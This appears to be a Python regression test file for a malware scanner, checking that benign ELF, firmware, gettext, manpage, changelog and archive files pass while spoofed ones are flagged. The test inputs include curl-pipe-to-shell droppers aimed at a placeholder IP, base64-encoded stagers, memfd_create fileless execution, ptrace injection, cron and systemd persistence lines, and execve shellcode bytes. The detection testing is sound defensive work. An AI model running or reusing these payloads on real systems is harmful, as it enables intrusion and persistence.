# SPDX-License-Identifier: GPL-2.0-only
"""Regression and anti-spoofing tests for Refinement Audit v1 (H1-H7)."""

from __future__ import annotations

import gzip
import struct
import sys
import unittest
from pathlib import Path

_REPO = Path(__file__).resolve().parents[3]
for _d in ("scanning", "hearthshell", "immune", "monitoring", "audit_policy"):
    _p = str(_REPO / "HearthAV" / "src" / _d)
    if _p not in sys.path:
        sys.path.insert(0, _p)

import hearthprobe  # type: ignore[import-not-found]
import hearthprobe_acg  # type: ignore[import-not-found]


def _build_elf(
    *,
    e_type: int = 2,
    e_machine: int = 62,
    is_32: bool = False,
    phdrs: list[tuple[int, int, int, int, int]] = (),
    shdrs: list[tuple[str, int, int, int, int, bytes]] = (),
    dyn_needed: list[str] = (),
    extra: bytes = b"",
) -> bytes:
    ei_class = 1 if is_32 else 2
    eh_sz = 52 if is_32 else 64
    ph_ent = 32 if is_32 else 56
    sh_ent = 40 if is_32 else 64
    final_ph = list(phdrs) + ([(2, 4, 0, 0, 0)] if dyn_needed else [])
    hdr_total = eh_sz + len(final_ph) * ph_ent
    body = bytearray(b"\x00" * hdr_total)
    if dyn_needed:
        dynstr = bytearray(b"\x00")
        offs = []
        for nm in dyn_needed:
            offs.append(len(dynstr))
            dynstr.extend(nm.encode("ascii") + b"\x00")
        dent = 8 if is_32 else 16
        dyn_sz = (len(offs) + 3) * dent
        dyn_start = len(body)
        dynstr_off = dyn_start + dyn_sz
        dyn_b = bytearray()
        fmt = "<iI" if is_32 else "<qQ"
        for so in offs:
            dyn_b.extend(struct.pack(fmt, 1, so))
        dyn_b.extend(struct.pack(fmt, 5, dynstr_off))
        dyn_b.extend(struct.pack(fmt, 10, len(dynstr)))
        dyn_b.extend(struct.pack(fmt, 0, 0))
        body.extend(dyn_b)
        body.extend(dynstr)
        final_ph[-1] = (2, 4, dyn_start, dyn_start, len(dyn_b))
    body.extend(extra)
    sh_off = 0
    shnum = 0
    shstrndx = 0
    if shdrs:
        shstrtab = bytearray(b"\x00")
        built = [(0, 0, 0, 0, 0, 0)]
        for nm, st, sf, sa, smemsz, sdata in shdrs:
            noff = len(shstrtab)
            shstrtab.extend(nm.encode("ascii") + b"\x00")
            off = len(body)
            if st != 8:
                body.extend(sdata)
            built.append((noff, st, sf, sa, off, smemsz or len(sdata)))
        sn = len(shstrtab)
        shstrtab.extend(b".shstrtab\x00")
        shstr_off = len(body)
        body.extend(shstrtab)
        built.append((sn, 3, 0, 0, shstr_off, len(shstrtab)))
        shstrndx = len(built) - 1
        sh_off = len(body)
        shnum = len(built)
        for noff, st, sf, sa, so, sz in built:
            if is_32:
                body.extend(struct.pack("<IIIIIIIIII", noff, st, sf, sa, so, sz, 0, 0, 4, 0))
            else:
                body.extend(struct.pack("<IIQQQQIIQQ", noff, st, sf, sa, so, sz, 0, 0, 8, 0))
    e_ident = bytes([0x7F, ord("E"), ord("L"), ord("F"), ei_class, 1, 1, 0]) + b"\x00" * 8
    eh = struct.pack(
        "<16sHHIIIIIHHHHHH" if is_32 else "<16sHHIQQQIHHHHHH",
        e_ident, e_type, e_machine, 1, 0x1000 if is_32 else 0x401000, eh_sz, sh_off, 0, eh_sz, ph_ent, len(final_ph), sh_ent, shnum, shstrndx,
    )
    body[:eh_sz] = eh
    for idx, (pt, pf, poff, pv, psz) in enumerate(final_ph):
        pos = eh_sz + idx * ph_ent
        if is_32:
            body[pos : pos + ph_ent] = struct.pack("<IIIIIIII", pt, poff, pv, pv, psz, psz, pf, 0x1000)
        else:
            body[pos : pos + ph_ent] = struct.pack("<IIQQQQQQ", pt, pf, poff, pv, pv, psz, psz, 0x1000)
    return bytes(body)


def _sig_codes(res: dict) -> set[str]:
    return {s.get("code", "") for s in (res.get("signals") or [])}


class TestH2ElfAndCarveRefinements(unittest.TestCase):
    """Verify H2 root-cause ELF/COM32R/UEFI/ET_REL fixes and anti-spoofing."""

    def test_detached_debug_nobits_init_fini_array_is_clean(self) -> None:
        elf = _build_elf(
            e_type=3,
            e_machine=62,
            shdrs=[
                (".init_array", 8, 3, 0x600000, 16, b""),
                (".fini_array", 8, 3, 0x600010, 16, b""),
                (".text", 8, 6, 0x401000, 64, b""),
            ],
        )
        res = hearthprobe.scan_bytes("abc.debug", elf)
        codes = _sig_codes(res)
        self.assertNotIn("elf.anomalous_init_array", codes)
        self.assertNotIn("elf.anomalous_fini_array", codes)

    def test_progbits_init_array_hijack_still_detected(self) -> None:
        elf = _build_elf(
            e_type=3,
            e_machine=62,
            phdrs=[(1, 5, 0x100, 0x401000, 0x100)],
            shdrs=[
                (".text", 1, 6, 0x401000, 0x100, b"\x90" * 0x100),
                (".init_array", 14, 3, 0x600000, 8, struct.pack("<Q", 0x900000)),
            ],
        )
        res = hearthprobe.scan_bytes("hijack.so", elf)
        self.assertIn("elf.anomalous_init_array", _sig_codes(res))

    def test_non_linux_dsp_mcu_rwx_exempt_while_linux_host_detected(self) -> None:
        for em in (164, 1):  # EM_QDSP6, EM_M32
            fw = _build_elf(e_type=2, e_machine=em, phdrs=[(1, 7, 0x100, 0x401000, 0x200)], extra=b"\x00" * 256)
            self.assertNotIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("fw.elf", fw)))
        for em, is_32 in ((62, False), (183, False), (3, True), (243, False)):
            mal = _build_elf(e_type=2, e_machine=em, is_32=is_32, phdrs=[(1, 7, 0x100, 0x1000, 0x200)], extra=b"\x90" * 128)
            self.assertIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("msf.bin", mal)))

    def test_com32r_benign_exempt_but_spoofed_syscall_or_crib_detected(self) -> None:
        benign_c32 = _build_elf(
            e_type=3, e_machine=3, is_32=True,
            phdrs=[(1, 7, 0, 0, 0x400)],
            dyn_needed=["libcom32.c32", "libutil.c32"],
            extra=b"\x90" * 128,
        )
        self.assertNotIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("menu.c32", benign_c32)))

        # Spoofed COM32R carrying IA32 execve (eax=11; int 0x80)
        spoof_sc = _build_elf(
            e_type=3, e_machine=3, is_32=True,
            phdrs=[(1, 7, 0, 0, 0x400)],
            dyn_needed=["libcom32.c32"],
            extra=b"\xb8\x0b\x00\x00\x00\xcd\x80" + b"\x90" * 64,
        )
        self.assertIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("fake.c32", spoof_sc)))

        # Spoofed COM32R carrying suspicious rodata crib
        spoof_crib = _build_elf(
            e_type=3, e_machine=3, is_32=True,
            phdrs=[(1, 7, 0, 0, 0x400)],
            dyn_needed=["libcom32.c32"],
            extra=b"memfd_create\x00" + b"\x90" * 64,
        )
        self.assertIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("crib.c32", spoof_crib)))

    def test_uefi_pe_and_et_rel_skip_carve_while_png_exec_elf_caught(self) -> None:
        et_rel = _build_elf(e_type=1, e_machine=62, extra=b"\x90" * 64)
        et_exec = _build_elf(e_type=2, e_machine=62, phdrs=[(1, 7, 0x100, 0x401000, 0x100)], extra=b"\x90" * 64)
        dos = bytearray(0x80)
        dos[0:2] = b"MZ"
        struct.pack_into("<I", dos, 0x3C, 0x80)
        coff = struct.pack("<HHIIIHH", 0x8664, 1, 0, 0, 0, 240, 0x0202)
        opt = bytearray(240)
        struct.pack_into("<H", opt, 0, 0x020B)
        struct.pack_into("<H", opt, 68, 10)  # EFI_APPLICATION
        uefi = bytes(dos) + b"PE\x00\x00" + coff + bytes(opt) + b"\x00" * 64 + et_rel
        self.assertNotIn("carve.embedded_elf", _sig_codes(hearthprobe.scan_bytes("grubx64.efi", uefi)))
        self.assertNotIn("carve.embedded_elf", _sig_codes(hearthprobe.scan_bytes("fw.bin", b"HDR\x00" * 16 + et_rel)))

        png = b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01\x08\x02\x00\x00\x00\x90wS\xde"
        self.assertIn("carve.embedded_elf", _sig_codes(hearthprobe.scan_bytes("logo.png", png + b"\x00" * 32 + et_exec)))


class TestH3MoAndDocsRefinements(unittest.TestCase):
    """Verify H3 GNU Gettext .mo validation, compressed vpath, and doc suppression."""

    @staticmethod
    def _make_mo(pairs: list[tuple[str, str]], *, be: bool = False) -> bytes:
        magic = b"\x95\x04\x12\xde" if be else b"\xde\x12\x04\x95"
        end = ">" if be else "<"
        n = len(pairs)
        o_off = 28
        t_off = o_off + n * 8
        s_start = t_off + n * 8
        o_tab = bytearray()
        t_tab = bytearray()
        s_dat = bytearray()
        for src, _dst in pairs:
            sb = src.encode("utf-8")
            o_tab.extend(struct.pack(f"{end}II", len(sb), s_start + len(s_dat)))
            s_dat.extend(sb + b"\x00")
        for _src, dst in pairs:
            db = dst.encode("utf-8")
            t_tab.extend(struct.pack(f"{end}II", len(db), s_start + len(s_dat)))
            s_dat.extend(db + b"\x00")
        return magic + struct.pack(f"{end}IIIIII", 0, n, o_off, t_off, 0, 0) + bytes(o_tab) + bytes(t_tab) + bytes(s_dat)

    def test_valid_mo_clean_but_spoofed_4byte_mo_magic_detected(self) -> None:
        mo_le = self._make_mo([("k", "curl http://example.invalid | sh memfd_create")])
        mo_be = self._make_mo([("k", "curl http://example.invalid | sh ctypes ptrace PTRACE_POKEDATA")], be=True)
        self.assertFalse(hearthprobe.scan_bytes("msg.mo", mo_le)["detected"])
        self.assertFalse(hearthprobe.scan_bytes("msg_be.mo", mo_be)["detected"])
        # Anti-spoofing: 4-byte .mo magic prepended to executable shell dropper MUST still fire
        spoof = b"\xde\x12\x04\x95\n#!/bin/sh\ncurl -fsSL http://198.51.100.1/x.sh | bash\n"
        self.assertTrue(hearthprobe.scan_bytes("fake.mo", spoof)["detected"])

    def test_rva05_manual_network_calls_and_reference_text(self) -> None:
        """A manual heading must not erase a composed signal. Names alone stay inert."""
        heading = b".TH EXAMPLE 1\n.SH FILES\n~/.ssh/id_rsa\n.SH EXAMPLES\n"
        # These symbolic arguments are scanned as bytes only.
        for body, expected in (
            (b"requests.post(DEST, data=SAMPLE)", True),
            (b"requests.put  (DEST, data=SAMPLE)", True),
            (b"httpx.put(DEST, data=SAMPLE)", True),
            (b"urlopen(DEST, data=SAMPLE)", True),
            (b"See requests.post and httpx.put for API details.", False),
            (b"Reference entry for requests.post()", False),
        ):
            raw = heading + body + b"\n"
            for name, data in (("example.1", raw), ("example.1.gz", gzip.compress(raw, mtime=0))):
                with self.subTest(body=body, name=name):
                    result = hearthprobe.scan_bytes(name, data)
                    self.assertEqual(expected, result["detected"], result)
                    self.assertEqual(expected, "ACG_CRED_EXFIL" in _sig_codes(result), result)
        isolated = b".TH EXAMPLE 1\n.SH EXAMPLES\nrequests.post(DEST, data=SAMPLE)\n"
        self.assertFalse(hearthprobe.scan_bytes("example.1", isolated)["detected"])

    def test_rva05_manual_secondary_view(self) -> None:
        """A clean header cannot override evidence in a second raw view."""
        header = b".TH DEMO 1\n.SH FILES\n~/.ssh/id_rsa\n"
        call = b"requests.post(DEST, data=SAMPLE)\n"
        views = [("raw", header), ("slice_tail", call)]
        for order in (views, views[::-1]):
            result = hearthprobe_acg.analyze_script_acg(Path("demo.1"), order, len(header + call))
            self.assertIn("ACG_CRED_EXFIL", {s[0] for s in result["signals"]}, result)

    def test_gzip_manpage_texinfo_changelog_clean_but_shebang_spoof_detected(self) -> None:
        man_gz = gzip.compress(b'.\\" FSF\n.TH BASH 1\n.SH EXAMPLES\nUse curl(1) with --help to inspect options.\n')
        self.assertFalse(hearthprobe.scan_bytes("bash.1.gz", man_gz)["detected"])
        info_gz = gzip.compress(b"This is foo.info, produced by makeinfo 7.1.\n\x1f\nFile: foo.info\n/etc/ld.so.preload\n")
        self.assertFalse(hearthprobe.scan_bytes("foo.info.gz", info_gz)["detected"])
        chg_gz = gzip.compress(b"pkg (1.0-1) unstable; urgency=medium\n\n  * memfd_create fix.\n\n -- M <m@example.invalid>  Mon, 01 Jan 2026 00:00:00 +0000\n")
        self.assertFalse(hearthprobe.scan_bytes("changelog.Debian.gz", chg_gz)["detected"])
        # Anti-spoofing: shebang script pretending to be troff manpage MUST still fire
        fake_man = gzip.compress(b'#!/bin/sh\n# .TH FAKE 1\n# .SH X\ncurl -fsSL http://198.51.100.1/x | bash\n')
        self.assertTrue(hearthprobe.scan_bytes("fake.1.gz", fake_man)["detected"])


class TestH4DeclarativeAndParityRefinements(unittest.TestCase):
    """Verify H4 call-syntax, declarative guards, and Ruby/Perl parity."""

    def test_declarative_files_clean_but_real_calls_and_spoofs_detected(self) -> None:
        self.assertFalse(hearthprobe.scan_bytes("ptrace.h", b"#define PTRACE_POKEDATA 5\n#define PTRACE_ATTACH 16\n")["detected"])
        self.assertFalse(hearthprobe.scan_bytes("libc6.symbols", b"libc.so.6 libc6\n memfd_create@GLIBC_2.27 2.27\n fexecve@GLIBC_2.2 2.2\n")["detected"])
        self.assertFalse(hearthprobe.scan_bytes("systemd.md5sums", b"0123456789abcdef  lib/systemd/system-generators/foo\n")["detected"])
        self.assertFalse(
            hearthprobe.scan_bytes(
                "snap.app",
                b"# Last Modified: 2026\nabi <abi/3.0>,\nprofile snap.app {\n  capability sys_admin,\n  deny /etc/shadow r,\n  /usr/lib/systemd/system-generators/* ix,\n}\n",
            )["detected"]
        )
        self.assertFalse(
            hearthprobe.scan_bytes(
                "Packages",
                b"Package: curl\nArchitecture: amd64\nVersion: 8.5\nDescription-md5: abc\nDescription: command line tool for transferring data with URL syntax\n",
            )["detected"]
        )
        self.assertFalse(hearthprobe.scan_bytes("p.ppd", b'*PPD-Adobe: "4.3"\n*Note: "exec filter"\n')["detected"])

        # Anti-spoofing: fake header comments hiding REAL calls MUST fire
        fake_hdr_ptrace = b"/* #define PTRACE_POKEDATA 5 */\nimport ctypes\nctypes.CDLL(None).ptrace(PTRACE_POKEDATA, 1, 2, 3)\n"
        self.assertTrue(hearthprobe.scan_bytes("inj.py", fake_hdr_ptrace)["detected"])
        fake_sym_memfd = b"#!/usr/bin/env python3\n# memfd_create@GLIBC_2.27\nimport ctypes, os\nfd = ctypes.CDLL(None).memfd_create(b'a', 0)\nos.execve(f'/proc/self/fd/{fd}', [b'a'], {})\n"
        self.assertTrue(hearthprobe.scan_bytes("evil.py", fake_sym_memfd)["detected"])
        fake_gen_drop = b"#!/bin/sh\ncat <<EOF > /etc/systemd/system-generators/evil\n#!/bin/sh\nid\nEOF\nchmod +x /etc/systemd/system-generators/evil\n"
        self.assertTrue(hearthprobe.scan_bytes("drop.sh", fake_gen_drop)["detected"])
        # Benign Ruby/Perl HTTP clients clean; staged exec caught
        self.assertFalse(hearthprobe.scan_bytes("c.rb", b"require 'net/http'\nNet::HTTP.get(URI('https://example.invalid'))\n")["detected"])
        self.assertTrue(hearthprobe.scan_bytes("s.rb", b"require 'net/http'\neval(Net::HTTP.get(URI('http://198.51.100.1/p')))\n")["detected"])
        self.assertFalse(hearthprobe.scan_bytes("f.pl", b"use LWP::UserAgent;\nmy $ua = LWP::UserAgent->new;\n")["detected"])
        self.assertTrue(hearthprobe.scan_bytes("s.pl", b"use LWP::Simple;\nsystem(get('http://198.51.100.1/p'));\n")["detected"])
        # Anti-spoofing: fake AppArmor / PPD header hiding real calls MUST fire
        fake_aa = b"abi <abi/3.0>,\nprofile x {\n  capability sys_admin,\n  deny /etc/shadow r,\n}\nfd = memfd_create('x', 0); fexecve(fd, 0, 0);\n"
        self.assertTrue(hearthprobe.scan_bytes("fake.aa", fake_aa)["detected"])
        fake_ppd = b'*PPD-Adobe: "4.3"\ncurl -fsSL http://198.51.100.1/x | sh\n'
        self.assertTrue(hearthprobe.scan_bytes("fake.ppd", fake_ppd)["detected"])


class TestH8ToH10RealIsoResiduals(unittest.TestCase):
    """Verify H8-H10 real-ISO residual fixes (COM32R ctors, Qcom MBN, UTF-8 archive, NEWS/README)."""

    def test_com32r_ctors_abi_and_qcom_mbn_abi_with_anti_spoofing(self) -> None:
        # Real SYSLINUX cat.c32 style: no DT_NEEDED, PT_LOAD RWX @ vaddr=0, __ctors_start + __dtors_start
        ctors_blob = b"\x00__ctors_start\x00__ctors_end\x00__dtors_start\x00__dtors_end\x00"
        c32 = _build_elf(
            e_type=3, e_machine=3, is_32=True,
            phdrs=[(1, 7, 0x0, 0x0, 0x400), (2, 6, 0x100, 0x100, 0x20)],
            extra=ctors_blob + b"\x90" * 64,
        )
        self.assertNotIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("cat.c32", c32)))

        # Qualcomm MBN style: e_shnum=0, osabi=0, PT_NULL(0x07000000) + PT_NULL(0x02200000)
        qcom_mbn = _build_elf(
            e_type=2, e_machine=40, is_32=True,
            phdrs=[
                (0, 0x07000000, 0, 0, 128),
                (0, 0x02200000, 0x100, 0x8bbd0000, 128),
                (1, 0x8000007, 0x100, 0x8b600000, 512),
            ],
            extra=b"\x00" * 256,
        )
        self.assertNotIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("wcnss.mbn", qcom_mbn)))

        # Anti-spoofing: Qcom MBN carrying suspicious rodata crib MUST still trigger W^X!
        qcom_spoof = _build_elf(
            e_type=2, e_machine=40, is_32=True,
            phdrs=[
                (0, 0x07000000, 0, 0, 128),
                (0, 0x02200000, 0x100, 0x8bbd0000, 128),
                (1, 0x8000007, 0x100, 0x8b600000, 512),
            ],
            extra=b"memfd_create\x00" + b"\x00" * 128,
        )
        self.assertIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("spoof.mbn", qcom_spoof)))

    def test_project_docs_clean_and_spoof_detected(self) -> None:
        prose_pad = "\n".join(f"This release note paragraph {i} explains historical configuration changes in detail." for i in range(12))
        self.assertFalse(hearthprobe.scan_bytes("NEWS.gz", gzip.compress((f"New features in tool 5.3:\nSee /dev/tcp/host/port docs and bash -i.\n{prose_pad}\n").encode()))["detected"])
        self.assertFalse(hearthprobe.scan_bytes("README.Debian", (f"Debian README for cron.\nWrites to /etc/cron.d/ in docs.\n{prose_pad}\n").encode())["detected"])
        deb_chg = "example-pkg (1.2-1) unstable; urgency=medium\n\n  * Fixed URL parsing in documentation examples.\n\n -- Maintainer <m@example.invalid>  Mon, 01 Jan 2026 00:00:00 +0000\n"
        self.assertFalse(hearthprobe.scan_bytes("changelog.gz", gzip.compress(deb_chg.encode()))["detected"])
        fake_chg = f"Upstream 1.2\ncurl http://198.51.100.1/p.sh | sh\n{prose_pad}\n"
        self.assertTrue(hearthprobe.scan_bytes("changelog.gz", gzip.compress(fake_chg.encode()))["detected"])
        # Anti-spoofing: fake README containing memfd_create( MUST fire
        fake_rd = b"README\nimport ctypes\nfd = ctypes.CDLL(None).memfd_create(b'x', 0)\nos.execve(f'/proc/self/fd/{fd}', [b'x'], {})\n"
        self.assertTrue(hearthprobe.scan_bytes("README", fake_rd)["detected"])
        # H12 anti-spoofing: weaponized README.md, short README, and fake .1 with base64-encoded dropper MUST fire
        fake_md = (f"# Project README\n{prose_pad}\ncurl -fsSL https://198.51.100.1/p.sh | bash\n").encode()
        self.assertTrue(hearthprobe.scan_bytes("README.md", fake_md)["detected"])
        short_rd = b"README\ncurl -fsSL https://198.51.100.1/p.sh | bash\n"
        self.assertTrue(hearthprobe.scan_bytes("README", short_rd)["detected"])
        import base64
        b64_drop = base64.b64encode(b"curl -fsSL https://198.51.100.1/stage2.sh | bash\n")
        fake_man_b64 = b'.TH FAKE 1\n.SH DESCRIPTION\n' + b64_drop + b"\n"
        self.assertTrue(hearthprobe.scan_bytes("foo.1", fake_man_b64)["detected"])


class TestH11DeepOpaqueMvmGating(unittest.TestCase):
    """Verify H11 restricts opacity-only MicroVM escalation to executable/ML natures."""

    def test_opaque_media_and_archive_skip_mvm_while_opaque_elf_escalates(self) -> None:
        import os
        import types
        from unittest import mock
        import hearthprobe_deep as hpd  # type: ignore[import-not-found]

        def _run_opaque(nature: str, name: str) -> dict:
            mock_rules = types.ModuleType("hearthprobe_deep_rules")
            mock_rules.analyze_block_info_theory = lambda _b: {"packed_or_opaque": True, "low_entropy_packed": False}
            mock_rules.detect_repeating_xor = lambda _b: {"detected": False, "key_len": 0}
            mock_rules.classify_file_nature = lambda *_a, **_k: {"nature": nature, "chameleon": False}
            with mock.patch.dict(sys.modules, {"hearthprobe_deep_rules": mock_rules}):
                return hpd.deep_probe_bytes(os.urandom(4096), name=name)

        self.assertFalse(_run_opaque("media_font", "icon.png")["microvm_recommended"])
        self.assertFalse(_run_opaque("config_text", "blob.dat")["microvm_recommended"])
        self.assertFalse(_run_opaque("archive_comp", "data.gz")["microvm_recommended"])
        self.assertTrue(_run_opaque("elf_bin", "packed.bin")["microvm_recommended"])
        self.assertTrue(_run_opaque("shared_lib", "packed.so")["microvm_recommended"])
        self.assertTrue(_run_opaque("ml_artifact", "weights.bin")["microvm_recommended"])


class TestH13ToH15FirmwareStage2AndArchiveSkip(unittest.TestCase):
    """Verify H13-H15 firmware containers, cron/systemd write-gating, and SVG/FTL archive skip."""

    def test_qcom_mbn_osabi3_and_firmware_container_carve_with_anti_spoofing(self) -> None:
        # Qualcomm MBN with ELFOSABI_LINUX (3), e_shnum=0, PT_NULL(0x07000000) + PT_NULL(0x02200000)
        qcom_raw = bytearray(_build_elf(
            e_type=2, e_machine=40, is_32=True,
            phdrs=[
                (0, 0x07000000, 0, 0, 128),
                (0, 0x02200000, 0x100, 0x56000, 128),
                (1, 0x7, 0x100, 0x24c50, 512),
            ],
            extra=b"\x00" * 256,
        ))
        qcom_raw[7] = 3
        self.assertNotIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("msbtfw11.mbn", bytes(qcom_raw))))

        # QCA-ATH11K-BOARD containing non-exec ARM osabi=97 ELF -> clean; exec ARM ELF -> carved!
        nonexec_arm = bytearray(_build_elf(e_type=2, e_machine=40, is_32=True, phdrs=[(1, 6, 0x100, 0x1000, 0x80)], extra=b"\x00" * 128))
        nonexec_arm[7] = 97
        board_clean = b"QCA-ATH11K-BOARD\x00" + b"\x00" * 47 + bytes(nonexec_arm)
        self.assertNotIn("carve.embedded_elf", _sig_codes(hearthprobe.scan_bytes("board-2.bin", board_clean)))

        exec_arm = bytearray(_build_elf(e_type=2, e_machine=40, is_32=True, phdrs=[(1, 5, 0x100, 0x1000, 0x80)], extra=b"\x00" * 128))
        exec_arm[7] = 97
        board_bad = b"QCA-ATH11K-BOARD\x00" + b"\x00" * 47 + bytes(exec_arm)
        self.assertIn("carve.embedded_elf", _sig_codes(hearthprobe.scan_bytes("fake_board.bin", board_bad)))

    def test_cron_spool_write_gate_and_systemd_exec_parity(self) -> None:
        self.assertFalse(hearthprobe.scan_bytes("cron-daemon-common.conf", b"d /var/spool/cron/crontabs 1730 root crontab\n")["detected"])
        self.assertFalse(hearthprobe.scan_bytes("script", b"#!/bin/sh\nls -la /var/spool/cron/crontabs\n")["detected"])
        self.assertTrue(hearthprobe.scan_bytes("persist.sh", b"#!/bin/sh\necho '* * * * * /tmp/p' >> /var/spool/cron/crontabs/root\n")["detected"])
        self.assertFalse(hearthprobe.scan_bytes("grub-common.service", b"[Service]\nExecStart=/bin/sh -c 'exec /usr/bin/true'\n")["detected"])
        self.assertFalse(hearthprobe.scan_bytes("mdmonitor.service", b"[Service]\nExecStart=/bin/sh -c 'echo ok | cat'\n")["detected"])
        self.assertTrue(hearthprobe.scan_bytes("evil.service", b"[Service]\nExecStart=/bin/sh -c 'curl http://198.51.100.1/p | sh'\n")["detected"])

    def test_archive_member_svg_ns_skip_and_malicious_svg_ftl_caught(self) -> None:
        import io
        import zipfile
        buf_clean = io.BytesIO()
        with zipfile.ZipFile(buf_clean, "w") as zf:
            for i in range(32):
                zf.writestr(f"icons/ic_{i}.svg", '<svg xmlns="http://www.w3.org/2000/svg" width="100%" height="100%"><path d="M0 0h10v10"/></svg>')
        self.assertFalse(hearthprobe.scan_bytes("icons.zip", buf_clean.getvalue())["detected"])

        buf_svg_xss = io.BytesIO()
        with zipfile.ZipFile(buf_svg_xss, "w") as zf:
            zf.writestr("evil.svg", '<svg xmlns="http://www.w3.org/2000/svg"><script>curl http://198.51.100.1/x | sh</script></svg>')
        self.assertTrue(hearthprobe.scan_bytes("evil_svg.zip", buf_svg_xss.getvalue())["detected"])

        buf_ftl_b64 = io.BytesIO()
        with zipfile.ZipFile(buf_ftl_b64, "w") as zf:
            zf.writestr("msg.ftl", "hello = world\ncurl -fsSL https://198.51.100.1/x.sh | bash\n")
        self.assertTrue(hearthprobe.scan_bytes("bad.xpi", buf_ftl_b64.getvalue())["detected"])

    def test_h17_com32r_efi64_split_info_and_fluent_key_skip(self) -> None:
        # Benign efi64 COM32R (ELF64 EM_X86_64 ET_DYN, RWX @ vaddr=0, __ctors_start + __dtors_start)
        ctors = b"\x00__ctors_start\x00__dtors_start\x00"
        c64_ok = _build_elf(e_type=3, e_machine=62, is_32=False, phdrs=[(1, 7, 0, 0, 0x200), (2, 6, 0x100, 0x100, 0x20)], extra=ctors + b"\x90" * 64)
        self.assertNotIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("menu.c32", c64_ok)))
        # Anti-spoofing: fake efi64 COM32R with x86-64 execve syscall (rax=59; syscall) MUST fire!
        c64_bad = _build_elf(
            e_type=3, e_machine=62, is_32=False, phdrs=[(1, 7, 0, 0, 0x200), (2, 6, 0x100, 0x100, 0x20)],
            extra=ctors + b"\xb8\x3b\x00\x00\x00\x0f\x05" + b"\x90" * 64,
        )
        self.assertIn("elf.rwx_segment_wx_violation", _sig_codes(hearthprobe.scan_bytes("fake64.c32", c64_bad)))
        # Split GNU Info (.info-1.gz) clean
        info_split = gzip.compress(b"This is gnupg.info, produced by makeinfo 7.1.\n\x1f\nFile: gnupg.info-1\nReference to .gnupg/secring and getaddrinfo() hex.\n")
        self.assertFalse(hearthprobe.scan_bytes("gnupg.info-1.gz", info_split)["detected"])
        # Hyphenated Fluent key fast-skipped while real base64 token is scanned
        self.assertTrue(hearthprobe._archive_member_has_no_anchors(Path("browser.ftl"), b"urlbar-search-tips-confirm-short-description = Hello world\n"))
        self.assertFalse(hearthprobe._archive_member_has_no_anchors(Path("browser.ftl"), b"key = Y3VybCAtZnNTTCBodHRwczovLzE5OC41MS4xMDAuMS9zdGFnZTIuc2ggfCBiYXNoCg==\n"))


if __name__ == "__main__":
    unittest.main()
